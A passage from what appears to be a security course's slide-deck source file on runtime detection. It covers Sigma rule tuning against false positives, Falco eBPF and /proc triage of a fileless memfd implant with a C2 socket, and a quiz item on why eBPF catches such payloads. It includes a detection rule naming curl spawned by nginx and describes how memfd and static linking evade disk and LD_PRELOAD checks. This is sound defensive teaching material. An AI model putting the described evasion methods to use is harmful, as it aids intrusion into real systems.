                      sublabel: 'Triggered by legitimate debug or init scripts',
                      value: 140,
                      displayValue: '~140 / day',
                      tone: 'accent',
                    },
                    {
                      label: 'Tuned Sigma + eBPF ancestry correlation',
                      sublabel: 'Web worker -> memfd_create + external connect()',
                      value: 3,
                      displayValue: '1–3 / day (high fidelity)',
                      tone: 'ok',
                    },
                  ]}
                  footnote="Illustrative production Security Operations Center (SOC) alert volume comparing unfiltered syscall auditing against behavioral ancestry + immutability rules."
                />
              </Fragment>

              <Fragment index={1}>
                <div
                  style={{
                    display: 'grid',
                    gridTemplateColumns: 'repeat(2, minmax(0, 1fr))',
                    gap: '0.6rem',
                  }}
                >
                  <div
                    style={{
                      minWidth: 0,
                      padding: '0.6rem 0.75rem',
                      borderRadius: 8,
                      border: '1px solid var(--accent-border)',
                      background: 'var(--bg-elevated)',
                      fontSize: '0.79rem',
                      lineHeight: 1.45,
                    }}
                  >
                    <strong style={{ color: 'var(--accent)' }}>Worked SNR Math (1,000 Pods, 1 Real Attack/Day)</strong>
                    <div style={{ marginTop: 4, color: 'var(--text-secondary)', fontFamily: 'var(--font-mono)', fontSize: '0.74rem' }}>
                      1,000 pods × 1,440 healthchecks = 1,440,000 events/day
                      <br />
                      • Tiny 0.01% false-positive rate → <strong>144 false alarms</strong>
                      <br />
                      &nbsp;&nbsp;Precision = 1 / (1 + 144) = <strong style={{ color: 'var(--danger)' }}>0.69%</strong> (drowned!)
                      <br />
                      • Add parent + exclude localhost healthz → <strong>~1 false alarm</strong>
                      <br />
                      &nbsp;&nbsp;Precision = 1 / (1 + 1) = <strong style={{ color: 'var(--ok)' }}>50.0%</strong> (72× jump!)
                    </div>
                  </div>
                  <div
                    style={{
                      minWidth: 0,
                      padding: '0.6rem 0.75rem',
                      borderRadius: 8,
                      border: '1px solid var(--border-strong)',
                      background: 'var(--bg-subtle)',
                      fontSize: '0.77rem',
                      lineHeight: 1.4,
                    }}
                  >
                    <strong style={{ color: 'var(--text)' }}>Mini Portable Sigma Rule (YAML Preview)</strong>
                    <pre
                      style={{
                        margin: '0.35rem 0 0',
                        fontFamily: 'var(--font-mono)',
                        fontSize: '0.71rem',
                        color: 'var(--text-secondary)',
                        whiteSpace: 'pre-wrap',
                      }}
                    >{`title: Web Server Spawns curl
logsource: { product: linux, category: process_creation }
detection:
  parent: { ParentImage|endswith: '/nginx' }
  child:  { Image|endswith: '/curl' }
  ok_hc:  { CommandLine|contains: '127.0.0.1/healthz' }
  condition: parent and child and not ok_hc`}</pre>
                  </div>
                </div>
              </Fragment>

              <Fragment index={2}>
                <Callout kind="pitfall" title="Sigma Portability & Rule-Tuning Discipline">
                  <strong>Sigma</strong> is an open, vendor-neutral YAML schema compiled into queries for multiple <strong>SIEM</strong> backends (Splunk, Elastic, OpenSearch) so you never rewrite logic when changing vendors. To protect <strong>Signal-to-Noise Ratio (SNR)</strong>, every rule needs an explicit <em>false-positive owner</em>, ancestry exclusions (allowing package installs only in short-lived CI builds, never in production pods), and <strong>container-drift checks</strong> (flagging any binary executed after boot that was not inside the original read-only image layer).
                </Callout>
              </Fragment>
            </div>
          ),
          notes: (
            <>
              <p>
                Notice the chart uses a logarithmic scale — each bar down is not just slightly smaller, it is orders of magnitude quieter! Unfiltered <code>auditd</code> floods a Security Operations Center (SOC) with ~48,000 events a day per 1,000 pods, causing human analysts to tune out or click &ldquo;dismiss all.&rdquo;
              </p>
              <p>
                The worked SNR calculation shows the <strong>base-rate trap</strong> in plain arithmetic. Even a seemingly impressive 99.99% accurate rule (only a 0.01% false-positive rate) firing on 1.44 million harmless container healthchecks every day still generates 144 false alarms — burying the 1 real intrusion at 0.69% precision. Simply checking process ancestry (was the parent <code>nginx</code>?) and excluding local <code>127.0.0.1/healthz</code> probes shrinks false alarms to roughly 1 per day, jumping precision 72× to 50%!
              </p>
              <p>
                The mini YAML card introduces <strong>Sigma</strong> before we expand it into a full CI pipeline in Section 11.3: write the rule once in plain YAML, then compile it for whichever log search engine your team runs. Remember the golden property of immutable production containers: code should never be downloaded or modified after the container boots, so container-drift rules give remarkably clean signal.
              </p>
            </>
          ),
          references: [
            {
              label: 'Sigma — Generic Signature Format for SIEM Systems',
              venue: 'SigmaHQ Open Specification',
              year: 2024,
            },
          ],
        },
        {
          id: 'falco-ebpf-proc-triage-cli',
          title: 'CLI Forensics: Falco eBPF Triage & /proc/<pid>/exe Inspection',
          subtitle: 'Recovering fileless memfd payloads and deleted binaries before the process exits',
          tag: 'Internals · Forensic Triage',
          fragments: 2,
          takeaway:
            'Even if an attacker unlinks their binary on disk or runs from memfd_create(), the kernel holds an open inode reference at /proc/<pid>/exe that responders can hash and extract while the process lives.',
          visual: (
            <div style={{ display: 'flex', flexDirection: 'column', gap: '0.78rem' }}>
              <Fragment index={0}>
                <CodeWalkthrough
                  title="Triage a Suspicious Runtime Alert via Falco & /proc"
                  filename="triage_runtime_alert.sh"
                  language="bash"
                  code={`# 1. Run Falco with modern eBPF probe & print JSON alerts for container drift
falco --modern-bpf -o json_output=true -r /etc/falco/falco_rules.yaml

# 2. Inspect suspicious Process ID (PID) command line & deleted / memfd executable
ls -la /proc/4812/exe        # Shows -> /tmp/implant (deleted) or /memfd:x (deleted)
cat /proc/4812/cmdline | tr '\\0' ' '; echo

# 3. Hash & stream the unlinked binary off-host (WORM S3 / attached forensic volume)
sha256sum /proc/4812/exe
aws s3 cp /proc/4812/exe s3://ir-forensics-worm/inc-041/pid_4812.elf   # Requires root/CAP_SYS_PTRACE

# 4. Inspect open File Descriptors (FDs) & live network sockets before isolation
lsof -p 4812
ss -tunap | grep 4812`}
                  steps={[
                    {
                      title: 'Enable Kernel Modern eBPF Telemetry',
                      lines: [2],
                      tag: 'falco --modern-bpf',
                      explanation:
                        'Uses CO-RE (Compile Once – Run Everywhere) BPF ring buffers (Linux >= 5.8 BTF required) without kernel header compilation, emitting structured JSON alerts with container ID, user ID, and parent process.',
                    },
                    {
                      title: 'Spot Unlinked or Fileless Execution',
                      lines: [5, 6],
                      tag: '/proc/<pid>/exe',
                      explanation:
                        'When malware deletes its ELF file after execve() or runs via memfd_create(), /proc/<pid>/exe resolves with "(deleted)" or "/memfd:..."—an immediate high-signal IOC.',
                    },
                    {
                      title: 'Stream the In-Memory ELF Off-Host via procfs',
                      lines: [9, 10],
                      tag: 'sha256sum & WORM',
                      explanation:
                        'With CAP_SYS_PTRACE/root, /proc/<pid>/exe exposes the open memfd/unlinked inode bytes; stream evidence directly to an external forensic volume or Write-Once-Read-Many (WORM) S3 bucket rather than the compromised rootfs.',
                    },
                    {
                      title: 'Enumerate Open FDs & C2 Sockets',
                      lines: [13, 14],
                      tag: 'lsof & ss',
                      explanation:
                        'lsof reveals hidden pipes, deleted log handles, and credentials; ss -tunap maps the exact remote IP/port and socket state for containment.',
                    },
                  ]}
                />
              </Fragment>

              <Fragment index={1}>
                <div
                  style={{
                    padding: '0.55rem 0.75rem',
                    borderRadius: 8,
                    border: '1px solid var(--border-strong)',
                    background: 'var(--bg-subtle)',
                    fontFamily: 'var(--font-mono)',
                    fontSize: '0.73rem',
                    lineHeight: 1.5,
                    color: 'var(--text-secondary)',
                  }}
                >
                  <strong style={{ color: 'var(--text)' }}>Sample Live Output (What High-Signal Triage Actually Prints):</strong>
                  <div>lrwxrwxrwx 1 root root 0 /proc/4812/exe -&gt; <span style={{ color: 'var(--danger)' }}>&apos;/memfd:kworkerd (deleted)&apos;</span></div>
                  <div>lsof -p 4812  -&gt;  memfd:kworkerd   3u  IPv4  TCP  10.0.4.18:51842-&gt;<span style={{ color: 'var(--warn)' }}>198.51.100.44:443 (ESTABLISHED)</span></div>
                  <div>ss -tunap     -&gt;  ESTAB  0  0  10.0.4.18:51842  198.51.100.44:443  users:((&quot;kworkerd&quot;,pid=4812,fd=3))</div>
                </div>
              </Fragment>

              <Fragment index={2}>
                <Callout kind="invariant" title="Why Killing the Process Too Early Destroys /proc/<pid>/exe">
                  In Linux, deleting a filename only removes its directory entry — the underlying <strong>inode</strong> (data block pointer) stays alive as long as the running process holds it open via a <strong>File Descriptor (FD)</strong>. The instant you kill the process, the last reference closes and the kernel immediately frees those anonymous <code>memfd</code> pages and unlinked bytes, making payload recovery impossible unless volatile memory was captured first.
                </Callout>
              </Fragment>
            </div>
          ),
          notes: (
            <>
              <p>
                Step through the four commands in order — this is the exact muscle memory of a live Linux incident responder. First, Falco&apos;s <code>--modern-bpf</code> flag emits structured JSON alerts telling you which container and PID triggered a rule (here PID <code>4812</code>). Second, checking <code>/proc/4812/exe</code> asks the kernel&apos;s virtual filesystem (<code>procfs</code>) to show the real executable backing that running process. Look at the sample output card below the code: seeing <code>/memfd:kworkerd (deleted)</code> pretending to be a harmless kernel thread name is a classic smoking gun!
              </p>
              <p>
                Third, compute a SHA-256 hash and stream the bytes directly off the compromised host to a <strong>Write-Once-Read-Many (WORM)</strong> forensic bucket (where even compromised admins cannot overwrite or delete evidence). Reading <code>/proc/&lt;pid&gt;/exe</code> requires matching UID, root, or the Linux <code>CAP_SYS_PTRACE</code> capability. Never write big dumps onto the compromised host&apos;s own disk — you risk overwriting deleted forensic clues or filling up rootfs.
              </p>
              <p>
                Fourth, <code>lsof -p 4812</code> lists every open file descriptor (pipes, stolen credential files, sockets), and <code>ss -tunap</code> pins down the exact remote C2 IP address and port (<code>198.51.100.44:443</code>) so you know what to block and search for across the rest of your fleet. Bonus files worth checking in the same folder: <code>/proc/4812/maps</code> reveals injected <code>rwxp</code> memory regions, and <code>/proc/4812/environ</code> shows secret environment variables passed when the process started.
              </p>
            </>
          ),
          references: [
            {
              label: 'Linux Programmer’s Manual — proc(5) & memfd_create(2)',
              venue: 'Linux man-pages Project',
              year: 2024,
            },
          ],
        },
        {
          id: 'check-ebpf-runtime-detection',
          title: 'Retrieval Check · eBPF Telemetry & Fileless Execution',
          subtitle: 'Diagnose why kernel eBPF catches stealthy payloads that evade disk antivirus and auditd',
          tag: 'Check · Section 11.1',
          takeaway:
            'Kernel eBPF tracepoints intercept every raw syscall including memfd_create() and execveat() at the kernel boundary without Netlink drops or user-space hook tampering.',
          visual: (
            <CheckQuestion
              scenario="An attacker compromises a Go microservice container and executes a statically linked payload using memfd_create() followed by execveat(), bypassing libc and never touching disk."
              prompt="Why do kernel eBPF sensors like Falco and Cilium Tetragon reliably detect this payload where LD_PRELOAD hooks and disk scanners fail?"
              options={[
                {
                  id: 'a',
                  label: 'eBPF injects a shared library into Go binaries to rewrite static syscall instructions.',
                },
                {
                  id: 'b',
                  label: 'Every process must trap into kernel syscalls, which eBPF tracepoints inspect in-kernel.',
                },
                {
                  id: 'c',
                  label: 'eBPF periodically scans container overlay disks for known SHA-256 malware signatures.',
                },
                {
                  id: 'd',
                  label: 'eBPF forces user processes to forward plaintext logs across an unbuffered Netlink port.',
                },
              ]}
              correctId="b"
              explanation="Statically compiled Go or Rust binaries bypass libc and LD_PRELOAD hooks, and memfd_create() avoids writing files to disk. However, every process must still trap into the Linux kernel for memfd_create(), execveat(), and connect(), where eBPF tracepoints capture the event in-kernel over a zero-copy ring buffer."
            />
          ),
          notes: (
            <>
              <p>
                Pause and recall the three-box eBPF diagram before peeking at the answer. The attacker bypassed <em>user-space</em> hooks (<code>LD_PRELOAD</code>) by statically linking Go, and bypassed <em>disk</em> scanners by staging the binary only in RAM via <code>memfd_create()</code>. Ask yourself: what single boundary can a user-space program <strong>never</strong> bypass if it wants memory or network access?
              </p>
              <p>
                That is why <strong>Option B</strong> is right: every program — static or dynamic, on disk or fileless — must ask the Linux kernel through system calls, where verified eBPF tracepoints inspect the event directly. <strong>Option A</strong> is wrong because eBPF runs inside the kernel and never patches user-space binaries. <strong>Option C</strong> describes traditional disk antivirus, which misses memory-only <code>memfd</code> payloads and relies on fragile hashes. <strong>Option D</strong> describes legacy <code>auditd</code> Netlink queuing rather than eBPF&apos;s zero-copy ring buffer.
              </p>
            </>
          ),
        },
      ],
    },
  ],
};
